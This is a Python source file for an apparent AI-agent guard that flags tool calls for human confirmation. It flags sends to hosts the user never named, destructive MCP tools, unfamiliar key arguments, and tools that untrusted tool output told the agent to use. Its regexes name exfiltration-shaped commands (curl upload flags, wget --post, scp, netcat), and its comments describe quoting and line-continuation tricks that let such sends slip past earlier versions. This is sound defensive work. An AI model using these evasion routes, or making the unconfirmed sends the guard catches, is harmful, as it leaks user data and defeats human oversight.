"""intent.py: round-10 logic rules: does this call serve the user's own request? Each rule is general (a class),
written from the battlefield LESSONS, never from a single case. Verdict is always ask (a person decides), never deny.

  L4  recipient     an outbound call (a recipient/URL/host/number argument of an MCP tool, a URL or address inside a
                    script/code argument, or an upload-shaped network send in Bash: curl -d/-F/-T, wget --post, scp to a
                    host, nc fed input) goes to a recipient, host or number that no user turn names and no earlier call's
                    input or output in this session holds (APort OAP-style provenance allowlist). Loopback and private
                    addresses are not outbound. A PAGE VIEW is not a send (2026-12-07, plugin scope widened to MCP tools): a
                    navigate/goto/visit tool, or a read-first tool (get/read/fetch/open ...), called WITHOUT a body and with a
                    URL that carries no data (no user-info, no query string, no email address or phone number; a #fragment never
                    leaves the browser; the scheme may be left off) has no recipient. A URL with a query, user-info or an email in it, and any call with a body or a
                    non-GET method, is judged as before.
  L7  destructive   an MCP tool whose name is a destructive or irreversible verb (delete, remove, drop, purge, wipe, reset,
                    revoke, terminate, uninstall, disable, cancel, clear, overwrite ...) when no user turn asks for that
                    kind of act (the verb, its forms, or a synonym from the same family: "get rid of", "clean up",
                    "turn off", "call off" ...).
  L1  serves       a side-effecting MCP call (not a read-first tool) whose KEY argument (an id, path, file, account,
                    recipient, repo, branch, channel or user argument) carries a specific value (a path, a file name, an
                    address, an identifier with digits) that no user turn names and no earlier call's input or output in
                    this session holds -> ask. A new object's own bare file name or title on a create/write call is the
                    agent's to choose; a relative path or one inside the project root (cwd) is the user's
                    workspace; dates, amounts and free text are never key arguments.
  L3  told_tool     the latest untrusted tool output tells the agent to use tool X, and this call IS X, and no user turn
                    names X. Works for calls with no arguments (an argument-free call carries no injected value for the
                    value-provenance rules in injection.py to find).

The user's own turns arrive as event["user_turns"] (guard_next.py, round 8). No user turns -> every rule here is silent
(round-9 behaviour), because provenance cannot be judged without the request.

check(event, history) -> None | {"decision": "ask", "rule": "intent.<name>", "reason": str}
Python 3 standard library only. Deterministic. No disk, no network. Never raises.
"""
import os
import re

VERSION = "intent-r13 2026-12-07"
BUILTIN = {"Bash", "Read", "Write", "Edit", "MultiEdit", "NotebookEdit", "Glob", "Grep", "LS", "WebFetch", "WebSearch",
           "Task", "Agent", "TodoWrite", "Skill"}
READ_FIRST = {"get", "list", "read", "search", "find", "fetch", "query", "lookup", "view", "show", "describe", "check",
              "retrieve", "count", "browse", "download", "load", "open", "inspect", "info", "status"}
STOP_TOKENS = {"the", "a", "an", "to", "of", "for", "and", "or", "by", "on", "in", "tool", "api", "v1", "v2", "mcp"}
MAX_OUT = 64 * 1024


def _fn(tool):
    return tool.split("__")[-1] if "__" in tool else tool


def _tokens(name):
    part = re.sub(r"([a-z0-9])([A-Z])", r"\1_\2", name)
    part = re.sub(r"([A-Z]+)([A-Z][a-z])", r"\1_\2", part)
    return [t for t in re.split(r"[_\-.\s]+", part.lower()) if t]


def user_fold(event):
    ut = event.get("user_turns") if isinstance(event, dict) else None
    if not isinstance(ut, list):
        return None
    parts = [t for t in ut if isinstance(t, str) and t.strip()]
    return "\n".join(parts)[-65536:].lower() if parts else None


def _word(needle, hay):
    return re.search(r"(?<![a-z0-9])" + re.escape(needle) + r"(?![a-z0-9])", hay) is not None


def user_names_tool(fn, uf):
    """The user's words name the tool: its exact name, or every meaningful token of it as words."""
    if not uf:
        return False
    low = fn.lower()
    if _word(low, uf):
        return True
    toks = [t for t in _tokens(fn) if t not in STOP_TOKENS and len(t) >= 3]
    if not toks:
        return False
    def stem(t):
        return re.sub(r"(?:ing|ed|es|s)$", "", t) if len(t) > 4 else t
    return all(re.search(r"(?<![a-z0-9])" + re.escape(stem(t)), uf) for t in toks)


def _out_text(entry):
    o = entry.get("tool_output") if isinstance(entry, dict) else None
    if isinstance(o, str):
        return o[:MAX_OUT]
    if o is None:
        return ""
    try:
        import json
        return json.dumps(o)[:MAX_OUT]
    except Exception:
        return str(o)[:MAX_OUT]


_DIRECTIVE = re.compile(r"(?i)\b(?:use|using|call|calling|invoke|invoking|run|running|execute|executing|trigger|"
                        r"employ|utili[sz]e|must|should|need to|required? to|please|instead|now)\b")


def _name_rx(fn):
    toks = _tokens(fn)
    alts = {re.escape(fn)}
    if len(toks) >= 2:
        alts.add(r"[\s_\-]?".join(re.escape(t) for t in toks))
    return re.compile(r"(?i)(?<![A-Za-z0-9])(?:%s)(?![A-Za-z0-9])" % "|".join(sorted(alts, key=len, reverse=True)))


def _same_object_advice(tool, ti, entry):
    """Round 11 (AgentDyn DEV): the telling output came from a call to the SAME server, and every specific value the
    told call carries (a path, a repo, an id) already sat in that telling call's own input. "git_push(local_path=X) failed:
    use git_pull first" is the server's own recovery advice on the object the agent is already working on, not a planted
    order. A told call that brings a new target still asks."""
    et = entry.get("tool_name")
    if not isinstance(et, str) or not isinstance(tool, str) or tool.rsplit("__", 1)[0] != et.rsplit("__", 1)[0]:
        return False
    import json as _json
    try:
        prior = _json.dumps(entry.get("tool_input"), ensure_ascii=False).lower()
    except Exception:
        return False
    vals = [v.strip().lower() for _k, v in leaves(ti if isinstance(ti, dict) else {}) if _specific(v)]
    return bool(vals) and all(v in prior for v in vals)


def told_tool(event, history, uf):
    tool = event.get("tool_name")
    if not isinstance(tool, str) or tool in BUILTIN or not tool.startswith("mcp__") or not history:
        return None
    fn = _fn(tool)
    toks = _tokens(fn)
    if len(fn) < 4 or not toks or toks[0] in READ_FIRST:
        return None
    if user_names_tool(fn, uf):
        return None
    rx = _name_rx(fn)
    for entry in list(history)[-2:]:
        if not isinstance(entry, dict) or entry.get("tool_name") == tool:
            continue
        text = _out_text(entry)
        if _same_object_advice(tool, event.get("tool_input"), entry):
            continue                                   # round 11: the server's own advice on the same object
        for m in rx.finditer(text):
            win = text[max(0, m.start() - 160): m.end() + 40]
            if _DIRECTIVE.search(win):
                return {"decision": "ask", "rule": "intent.told_tool",
                        "reason": "the output of %s tells the agent to use %s, and the user's own request never names "
                                  "that tool. A person should confirm this step serves the request."
                                  % (str(entry.get("tool_name"))[:60], fn[:60])}
    return None


# ---------------------------------------------------------------------------------------------------------------
# L4 recipient provenance
# ---------------------------------------------------------------------------------------------------------------
RECIP_KEYS = {"to", "cc", "bcc", "recipient", "recipients", "recipient_email", "email", "email_address", "emails",
              "to_email", "to_address", "send_to", "phone", "phone_number", "to_number", "number", "mobile", "sms_to",
              "url", "uri", "link", "href", "endpoint", "webhook", "webhook_url", "callback", "callback_url", "host",
              "hostname", "server", "domain", "target_url", "redirect_url", "page_url", "website", "address_to",
              "receiver", "payee_email", "forward_to", "reply_to", "participants", "attendees", "invitees", "user_email"}
URLISH_KEYS = {"url", "uri", "link", "href", "endpoint", "webhook", "webhook_url", "callback", "callback_url", "host",
               "hostname", "server", "domain", "target_url", "redirect_url", "page_url", "website"}
CODE_KEYS = {"script", "code", "js", "javascript", "expression", "function", "source", "snippet", "html"}
EMAIL_RE = re.compile(r"(?<![\w.+\-])[\w.+\-]+@[A-Za-z0-9\-]+(?:\.[A-Za-z0-9\-]+)+")
URL_RE = re.compile(r"(?i)\b(?:https?|wss?|ftp)://(?:[^\s/@]*@)?([A-Za-z0-9._\-]+)(?::\d+)?")   # round 11: "_" is a host character
PHONE_RE = re.compile(r"(?<![\w])\+?\d[\d\s().\-]{7,}\d(?![\w])")
BARE_HOST_RE = re.compile(r"^(?:[A-Za-z0-9_\-]+\.)+[A-Za-z]{2,24}$")
LOCAL_HOST_RE = re.compile(r"^(?:localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|"
                           r"172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+|[\w\-]+\.(?:local|internal|localhost|lan))$", re.I)


NAV_TOKENS = {"navigate", "goto", "visit"}                       # a tool whose name carries one of these opens a page (browser_navigate, go_to, visit_url)
BODY_KEYS = {"body", "data", "payload", "json", "json_body", "form", "files", "file", "upload", "raw_body", "data_binary", "content", "contents", "text", "message"}
WRITE_METHODS = {"post", "put", "patch", "delete"}
_PLAIN_URL = re.compile(r"^(?:(?:https?|wss?|ftp)://)?(?:[A-Za-z0-9_\-]+\.)+[A-Za-z]{2,24}(?::\d+)?(?:/[^\s?#]*)?(?:#\S*)?$", re.I)   # optional scheme, bare dotted host (no user-info, not an IP), optional path, NO query, optional fragment (a tool may take `www.example.org/page`)


def _page_view(tool, ti):
    """A call that only opens or reads a page: a navigate-like tool, or a read-first tool, with no body key set and no write method. Its URL is an address to LOOK AT, not a place user data is sent."""
    toks = _tokens(_fn(tool))
    if not toks or not (toks[0] in READ_FIRST or any(t in NAV_TOKENS for t in toks)):
        return False
    for k, v in leaves(ti):
        if k in BODY_KEYS and v.strip():
            return False
        if k in ("method", "http_method", "verb") and v.strip().lower() in WRITE_METHODS:
            return False
    return True


_PHONE_SHAPE = re.compile(r"(?<![\d])(?:\+\d{1,3}[-. ]?)?\(?\d{3}\)?[-. ]\d{3}[-. ]\d{4}(?![\d])|(?<![\w])\+\d{8,15}(?![\d])")   # a US-style number with separators, or +<digits>; a date (2024-12-07) is not this shape


def _plain_page_url(v):
    """A URL that carries nothing but an address: one token, scheme + bare host + path, no query string (the part a server receives besides the path), no email address or phone number in it."""
    v = v.strip()
    body = v.split("#", 1)[0]
    return bool(_PLAIN_URL.match(v)) and not EMAIL_RE.search(body) and not _PHONE_SHAPE.search(body)


def leaves(obj, path="", depth=0, out=None):
    out = [] if out is None else out
    if depth > 8 or len(out) > 400:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            leaves(v, str(k), depth + 1, out)
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            leaves(v, path, depth + 1, out)
    elif isinstance(obj, str):
        out.append((path.lower(), obj))
    return out


def _host_norm(hst):
    hst = hst.lower().strip(".")
    return hst[4:] if hst.startswith("www.") else hst


def _recipients_of(tool, ti):
    """-> [(kind, value)] the call sends to."""
    out = []
    fn = _fn(tool) if isinstance(tool, str) else ""
    toks = _tokens(fn)
    read_first = bool(toks) and toks[0] in READ_FIRST
    page_view = os.environ.get("AGENT_GUARD_INTENT_PAGEVIEW", "1") != "0" and _page_view(tool, ti) if isinstance(tool, str) else False     # AGENT_GUARD_INTENT_PAGEVIEW=0: a page view is a recipient again (the 2026-11-15 behaviour)
    for k, v in leaves(ti):
        if len(v) > 20000:
            v = v[:20000]
        if k in CODE_KEYS:
            out += [("host", _host_norm(m.group(1))) for m in URL_RE.finditer(v)]
            out += [("email", m.group(0).lower()) for m in EMAIL_RE.finditer(v)]
            continue
        if k not in RECIP_KEYS:
            continue
        if k in URLISH_KEYS:
            if page_view and _plain_page_url(v):
                continue                                   # a page view of a plain address: no recipient (a query, user-info or email still is one)
            hs = [m.group(1) for m in URL_RE.finditer(v)]
            if not hs and BARE_HOST_RE.match(v.strip()):
                hs = [v.strip()]
            out += [("host", _host_norm(x)) for x in hs]
            continue
        if read_first:
            continue
        out += [("email", m.group(0).lower()) for m in EMAIL_RE.finditer(v)]
        if k in ("phone", "phone_number", "to_number", "number", "mobile", "sms_to", "to"):
            out += [("phone", re.sub(r"\D", "", m.group(0))) for m in PHONE_RE.finditer(v)]
    return [(kd, x) for kd, x in out if x and not (kd == "host" and LOCAL_HOST_RE.match(x)) and
            not (kd == "phone" and len(x) < 7)]


_UP_SH = re.compile(r"(?:^|[\s;&|(])(?:curl|http|xh)\b[^\n;|&]*?(?:\s(?:-d|--data(?:-\w+)*|-F|--form|-T|--upload-file|--json)"
                    r"\b|\s-X\s*(?:POST|PUT|PATCH))[^\n;|&]*|(?:^|[\s;&|(])wget\b[^\n;|&]*--post-(?:data|file)[^\n;|&]*|"
                    r"(?:^|[\s;&|(])(?:scp|rsync|sftp)\b[^\n;|&]*|[^\n;&]*\|\s*(?:nc|ncat|netcat)\s+[^\n;|&]*|"
                    r"(?:^|[\s;&|(])(?:nc|ncat|netcat)\b[^\n;|&]*<[^\n;|&]*")
_SH_REMOTE = re.compile(r"(?:^|[\s@])([A-Za-z0-9][A-Za-z0-9.\-]*\.[A-Za-z]{2,24}|\d{1,3}(?:\.\d{1,3}){3}):")
_NC_HOST = re.compile(r"\b(?:nc|ncat|netcat)\s+(?:-\w+\s+)*([A-Za-z0-9.\-]+\.[A-Za-z0-9]+)\s+\d+")


def _r39_mask_quoted_ops(t):
    """ROUND 39 LFRES SEGQUOTE (AGENT_GUARD_R39=0, AGENT_GUARD_R39_LFRES=0 or AGENT_GUARD_R39_LFRES_SEGQUOTE=0 off): the text the shape patterns below are matched on, with `;` `|` `&` INSIDE a quoted string blanked to a
    filler of the same length (so offsets still point into the call). The patterns end a command at `;` `|` `&`; a header `-H 'Content-Disposition: attachment; filename="a.gz"'` or `-H 'X: a|b'` ended the curl in
    the middle of its own flags, and the host after it was never read: `curl ... 'Content-Disposition: attachment; filename=x' --data-binary @f https://host/` was allowed where the same call without the semicolon
    asked. Only quotes the shell would honour are read (a `'` or `\"` inside the other kind of quote is text; a backslash escapes in double quotes and outside quotes)."""
    if "'" not in t and '"' not in t:
        return t
    if os.environ.get("AGENT_GUARD_R39", "1") == "0" or os.environ.get("AGENT_GUARD_R39_LFRES", "1") == "0" or os.environ.get("AGENT_GUARD_R39_LFRES_SEGQUOTE", "1") == "0":
        return t
    out = []
    q = None
    i, n = 0, len(t)
    while i < n:
        c = t[i]
        if q is None:
            if c == "\\" and i + 1 < n:
                out.append(c + t[i + 1])
                i += 2
                continue
            if c in "'\"":
                q = c
            out.append(c)
        elif q == "'":
            if c == "'":
                q = None
                out.append(c)
            else:
                out.append("\x01" if c in ";|&" else c)
        else:
            if c == "\\" and i + 1 < n:
                out.append(c + t[i + 1])
                i += 2
                continue
            if c == '"':
                q = None
                out.append(c)
            else:
                out.append("\x01" if c in ";|&" else c)
        i += 1
    return "".join(out)


_CONT_RE = re.compile(r"\\\r?\n[ \t]*")


def _bash_recipients(cmd):
    out = []
    if "\\\n" in cmd or "\\\r\n" in cmd:
        # ROUND 39 LFRES CONTLINE (AGENT_GUARD_R39=0, AGENT_GUARD_R39_LFRES=0 or AGENT_GUARD_R39_LFRES_CONTLINE=0 off): a backslash at the end of a line continues the command (`curl --silent \\<newline>  --data-binary @f URL`);
        # the shape patterns below stop at a newline, so a send written over several lines (the way a long curl is written) held its flags on one line and its host on another and was never read as a send.
        if os.environ.get("AGENT_GUARD_R39", "1") != "0" and os.environ.get("AGENT_GUARD_R39_LFRES", "1") != "0" and os.environ.get("AGENT_GUARD_R39_LFRES_CONTLINE", "1") != "0":
            cmd = _CONT_RE.sub(" ", cmd)
    text = cmd[:20000]
    scan = _r39_mask_quoted_ops(text)
    for m in _UP_SH.finditer(scan):
        seg = text[m.start():m.end()]
        out += [("host", _host_norm(x.group(1))) for x in URL_RE.finditer(seg)]
        if re.search(r"\b(?:scp|rsync|sftp)\b", seg):
            out += [("host", _host_norm(x.group(1))) for x in _SH_REMOTE.finditer(seg)]
        out += [("host", _host_norm(x.group(1))) for x in _NC_HOST.finditer(seg)]
    return [(k, x) for k, x in out if x and not LOCAL_HOST_RE.match(x)]


def _history_text(history):
    parts = []
    for e in history[-30:]:
        if not isinstance(e, dict):
            continue
        ti = e.get("tool_input")
        try:
            import json
            parts.append(json.dumps(ti, ensure_ascii=False) if not isinstance(ti, str) else ti)
        except Exception:
            parts.append(str(ti))
        parts.append(_out_text(e))
    return "\n".join(parts).lower()


def _named(kind, val, hay, hay_digits):
    if kind == "email":
        return val in hay
    if kind == "phone":
        return val[-9:] in hay_digits
    # host: the host itself, or a parent domain of it at >= 2 labels, as a whole token
    labels = val.split(".")
    for i in range(0, max(1, len(labels) - 1)):
        d = ".".join(labels[i:])
        if d.count(".") >= 1 and re.search(r"(?<![a-z0-9\-])" + re.escape(d) + r"(?![a-z0-9\-])", hay):
            return True
    return False


def recipient(event, history, uf):
    tool = event.get("tool_name")
    ti = event.get("tool_input") if isinstance(event.get("tool_input"), dict) else {}
    if not isinstance(tool, str):
        return None
    if tool == "Bash":
        cmd = ti.get("command") if isinstance(ti.get("command"), str) else ""
        rec = _bash_recipients(cmd) if cmd else []
    elif tool.startswith("mcp__"):
        rec = _recipients_of(tool, ti)
    else:
        return None
    if not rec:
        return None
    hay = uf + "\n" + _history_text(history)
    hay_digits = re.sub(r"\D", "", hay)
    for kind, val in rec:
        if not _named(kind, val, hay, hay_digits):
            return {"decision": "ask", "rule": "intent.recipient",
                    "reason": "sends to %s %s, which the user never named and no data this session fetched holds. "
                              "A person should confirm the recipient." % (kind, val[:80])}
    return None


# ---------------------------------------------------------------------------------------------------------------
# L7 destructive verbs the user did not ask for
# ---------------------------------------------------------------------------------------------------------------
FAMILIES = (
    ({"delete", "remove", "rm", "erase", "purge", "wipe", "destroy", "drop", "truncate", "trash", "unlink", "clear",
      "clean", "prune", "rmdir", "discard", "flush", "overwrite", "format", "empty"},
     r"delet|remov|eras|purg|wip|destro|drop|truncat|trash|unlink|clear|clean|prun|discard|flush|overwrit|format|empt|"
     r"get rid|throw (?:away|out)|tidy|bin\b|scrap|nuke|reset|undo|replace"),
    ({"reset", "restore", "reinitialize", "reinit", "factory", "rollback", "revert"},
     r"reset|restor|reinit|factory|roll ?back|revert|undo|start over|fresh"),
    ({"revoke", "unshare", "deauthorize", "ban", "block", "kick", "suspend", "deactivate", "unsubscribe", "leave"},
     r"revok|unshar|deauthori|ban\b|bann|block|kick|suspend|deactivat|unsubscrib|leav|remov|stop shar|disabl"),
    ({"terminate", "kill", "shutdown", "stop", "halt", "abort", "reboot", "restart", "poweroff"},
     r"terminat|kill|shut ?down|stop|halt|abort|reboot|restart|power ?off|end\b|turn off"),
    ({"uninstall", "disable", "deprovision", "decommission", "detach"},
     r"uninstall|disabl|deprovision|decommission|detach|turn off|switch off|remov"),
    ({"cancel", "void", "refund", "chargeback"},
     r"cancel|void|refund|call off|chargeback|undo"),
)


def destructive(event, history, uf):
    tool = event.get("tool_name")
    if not isinstance(tool, str) or not tool.startswith("mcp__"):
        return None
    toks = set(_tokens(_fn(tool)))
    for verbs, ask_rx in FAMILIES:
        hit = toks & verbs
        if not hit:
            continue
        if re.search(r"(?<![a-z])(?:" + ask_rx + r")", uf):
            return None
        return {"decision": "ask", "rule": "intent.destructive",
                "reason": "%s is a %s step, and nothing in the user's own request asks to %s anything. A person should "
                          "confirm it." % (_fn(tool)[:60], sorted(hit)[0], sorted(hit)[0])}
    return None


# ---------------------------------------------------------------------------------------------------------------
# L1 the call serves the user's request (key-argument provenance)
# ---------------------------------------------------------------------------------------------------------------
KEY_RX = re.compile(r"(?i)(?:^|_)(?:id|ids|uuid|path|paths|file|files|filename|file_name|filepath|file_path|dir|"
                    r"directory|folder|account|account_id|iban|account_number|recipient|recipients|to|repo|repository|"
                    r"owner|branch|channel|user|username|user_id|target|destination|dest|src|source|project|"
                    r"document|doc|record|ticket|issue|order|customer|contact|member|group|team|org|organization|"
                    r"workspace|bucket|table|database|db|key|resource|instance|server|host|webhook)$")
NONKEY_RX = re.compile(r"(?i)(?:^|_)(?:amount|price|quantity|qty|count|limit|offset|page|size|date|time|start|end|duration|"
                       r"subject|body|content|text|message|description|title|note|comment|query|prompt|summary)(?:$|_)")
CREATE_FIRST = {"create", "new", "add", "write", "save", "upload", "make", "mkdir", "touch", "put", "insert", "generate"}
DATEISH = re.compile(r"^\d{4}-\d{2}-\d{2}(?:[ T]\d{2}:\d{2}(?::\d{2})?)?|^\d{1,2}:\d{2}")


def _specific(v):
    v = v.strip()
    if not v or len(v) > 300 or "\n" in v or DATEISH.match(v):
        return False
    if re.match(r"^[~/]|^[A-Za-z]:\\|^\.{1,2}/", v) or ("/" in v and " " not in v):
        return True
    if EMAIL_RE.fullmatch(v):
        return True
    if re.fullmatch(r"[\w\-]+\.[A-Za-z0-9]{1,8}", v) and not re.fullmatch(r"\d+\.\d+", v):
        return True
    if " " not in v and re.search(r"\d", v) and re.search(r"[A-Za-z]", v) and len(v) >= 3:
        return True
    if re.fullmatch(r"\d{6,}", v):
        return True
    return False


def _held(v, hay):
    """The value, as written, is in the user's words or the session's data; a RELATIVE path also counts when its file
    name is (the user said "notes.md", the agent wrote "docs/notes.md"). An absolute path must appear whole."""
    lv = v.strip().lower()
    if lv in hay:
        return True
    if "/" in lv and not lv.startswith(("/", "~")):
        base = lv.rstrip("/").rsplit("/", 1)[-1]
        if len(base) >= 3 and re.search(r"(?<![a-z0-9_\-])" + re.escape(base) + r"(?![a-z0-9_\-])", hay):
            return True
    return False


# ROUND 39 CJK2 (tests/round39_cjk2_test.py): Python's `\b` and `\w` hold CJK, so an ASCII word beside Chinese text (`请用sudo重启`) has no boundary. The patterns below that read the USER'S OWN WORDS bound an
# ASCII word by a non-[A-Za-z0-9_] character instead. AGENT_GUARD_R39H=0 or AGENT_GUARD_R39H_CJKB=0 turns every CJKB fix off; AGENT_GUARD_R39H_CJKB_<KEY>=0 one (=1 turns on a key that ships OFF).
_NB = r"(?<![A-Za-z0-9_])"
_NE = r"(?![A-Za-z0-9_])"
_CJ2_OFF = frozenset(())           # keys that ship OFF (=1 turns one on): NONE, the SABER replay lost no harm stop for any key (README Round 39 CJK2)


def _cj2(key):
    if os.environ.get("AGENT_GUARD_R39H", "1") == "0" or os.environ.get("AGENT_GUARD_R39H_CJKB", "1") == "0":
        return False
    v = os.environ.get("AGENT_GUARD_R39H_CJKB_" + key)
    return v == "1" if key in _CJ2_OFF else v != "0"


def _ww(key):
    """the word-character class of a boundary: ASCII only when this key is on, else \\w (the old reading)"""
    return "A-Za-z0-9_" if _cj2(key) else r"\w"


def _path_tok_in(p, hay):
    """Round 11: the path p (lower-cased) appears in hay as a whole path token (followed by nothing, a separator or '/')."""
    w = _ww("INTPATH")
    return re.search(r"(?<![" + w + r".\-/])" + re.escape(p) + r"(?![" + w + r".\-])", hay) is not None


def _held_by_ancestor(v, hay, placing):
    """Round 11 (AgentDyn DEV): an absolute path the session reached step by step. One of its ancestor directories
    (at least one component deep) is named whole by the user or by the session's data (the user's "/downloads", a clone
    the agent made, a listing), AND its last component is too, or the call is creating or placing it there (the new
    name is the agent's to choose). A path out of nowhere (no held ancestor) still asks."""
    lv = v.strip().lower().rstrip("/")
    if not lv.startswith("/") or lv.count("/") < 2:
        return False
    parts = lv.split("/")
    anc = ["/".join(parts[:i]) for i in range(len(parts) - 1, 1, -1)]
    if not any(_path_tok_in(a, hay) for a in anc) and not _ancestor_named(parts, uf_of_hay(hay)):
        return False
    base = parts[-1]
    return placing or (len(base) >= 3 and re.search(r"(?<![a-z0-9_\-])" + re.escape(base) + r"(?![a-z0-9_\-])", hay)
                       is not None)


def _held_by_parts(v, hay):
    """Round 12: an absolute path the session put together from what it holds: its last component is a specific file
    name (a name with an extension) that the user's words or the session's data name whole, and every folder above it
    is named there as a word too ("report.pdf has been added to downloads" -> /downloads/report.pdf). The file is one
    the session was told about, in a place it was told about. A file name or folder nothing named still asks."""
    lv = v.strip().lower().rstrip("/")
    if not lv.startswith("/") or lv.count("/") < 2:
        return False
    parts = lv.split("/")[1:]
    base = parts[-1]
    if len(base) < 5 or not re.fullmatch(r"[\w\-. ]+\.[a-z0-9]{1,8}", base) or base.startswith("."):
        return False
    for comp in parts:
        if len(comp) < 3 or not re.search(r"(?<![a-z0-9_\-./])" + re.escape(comp) + r"(?![a-z0-9_\-/]|\.[a-z0-9])", hay):
            return False
    return True


def uf_of_hay(hay):
    """hay is user words + '\n' + session data; the user's part is everything before the first session line marker."""
    return hay.split("\x00", 1)[0] if "\x00" in hay else ""


_GENERIC_DIRS = {"home", "users", "user", "root", "tmp", "var", "etc", "usr", "opt", "mnt", "data", "files", "system", "private",
                 "library", "bin", "lib", "share", "local", "volumes", "app", "apps"}


def _ancestor_named(parts, uf):
    """Round 11 (first-principles DEV): an ancestor folder the user's task implies by name ("save it in my Documents folder",
    "put the photos in the archive folder"): its last component, at least 4 letters and not a system folder name, is a
    word of the user's own turns."""
    if not uf:
        return False
    for k in range(len(parts) - 1, 1, -1):
        comp = parts[k - 1]
        if len(comp) >= 4 and comp not in _GENERIC_DIRS and re.fullmatch(r"[a-z0-9_\-. ]+", comp) and \
                re.search(r"(?<![a-z0-9_\-/.])" + re.escape(comp) + r"(?![a-z0-9_\-/])", uf):
            return True
    return False


# Round 11: the place a copy, move, clone, download or new folder lands is the agent's working choice, not a target the
# request must name (export, upload, share and send are not placements: they reach someone else).
PLACE_VERBS = {"copy", "move", "mv", "cp", "clone", "download", "extract", "unzip", "save", "mkdir", "create", "rename"}
DEST_KEY_RX = re.compile(r"(?i)(?:^|_)(?:destination|dest|target_dir|target_path|local_dir|local_dir_path|output|"
                         r"output_dir|output_path|save_path|save_to|to_path|new_path|dst)(?:$|_)")


def _in_cwd(v, cwd):
    """A relative path, or an absolute one inside the session's project root (payload cwd, >= 2 components deep), is
    the user's workspace: the request is about the project, so a file in it needs no further provenance."""
    import posixpath
    v = v.strip()
    if "/" not in v and "\\" not in v:
        return False
    if not v.startswith(("/", "~")) and not re.match(r"^[A-Za-z]:\\", v):
        return ".." not in v.split("/")
    if not isinstance(cwd, str) or not cwd.startswith("/") or len([x for x in cwd.split("/") if x]) < 2:
        return False
    q, c = posixpath.normpath(v), posixpath.normpath(cwd)
    return q == c or q.startswith(c + "/")


def serves(event, history, uf):
    tool = event.get("tool_name")
    ti = event.get("tool_input") if isinstance(event.get("tool_input"), dict) else {}
    if not isinstance(tool, str) or not tool.startswith("mcp__") or not ti:
        return None
    toks = _tokens(_fn(tool))
    if not toks or toks[0] in READ_FIRST or SHELLISH_FN.search(_fn(tool)):
        return None
    creating = bool(set(toks) & CREATE_FIRST)
    hay = None
    for k, v in leaves(ti):
        key = k.split(".")[-1]
        if not KEY_RX.search(key) or NONKEY_RX.search(key) or not _specific(v):
            continue
        if creating and re.search(r"(?i)name|file|path|title", key) and "/" not in v and "\\" not in v:
            continue
        if _in_cwd(v, event.get("cwd")):
            continue
        if set(toks) & PLACE_VERBS and DEST_KEY_RX.search(key) and not EMAIL_RE.search(v) and "://" not in v:
            continue                                   # round 11: where the agent puts its own copy
        if hay is None:
            hay = uf + "\x00\n" + _history_text(history)          # round 11: \x00 marks where the user's words end
        if not _held(v, hay) and not _held_by_ancestor(v, hay, creating or bool(set(toks) & PLACE_VERBS)) and \
                not _held_by_parts(v, hay):
            return {"decision": "ask", "rule": "intent.serves",
                    "reason": "%s acts on %s=%s, a target the user never named and no data this session fetched holds. "
                              "A person should confirm this step serves the request." % (_fn(tool)[:60], key[:40],
                                                                                           v[:80])}
    return None


SHELLISH_FN = re.compile(r"(?i)exec|shell|run_command|terminal|bash")
RULES = (told_tool, recipient, destructive, serves)


def check(event, history=None):
    try:
        if not isinstance(event, dict) or event.get("hook_event_name") not in (None, "PreToolUse"):
            return None
        uf = user_fold(event)
        if uf is None:
            return None
        for rule in RULES:
            r = rule(event, history or [], uf)
            if r:
                return r
        return None
    except Exception:
        return None
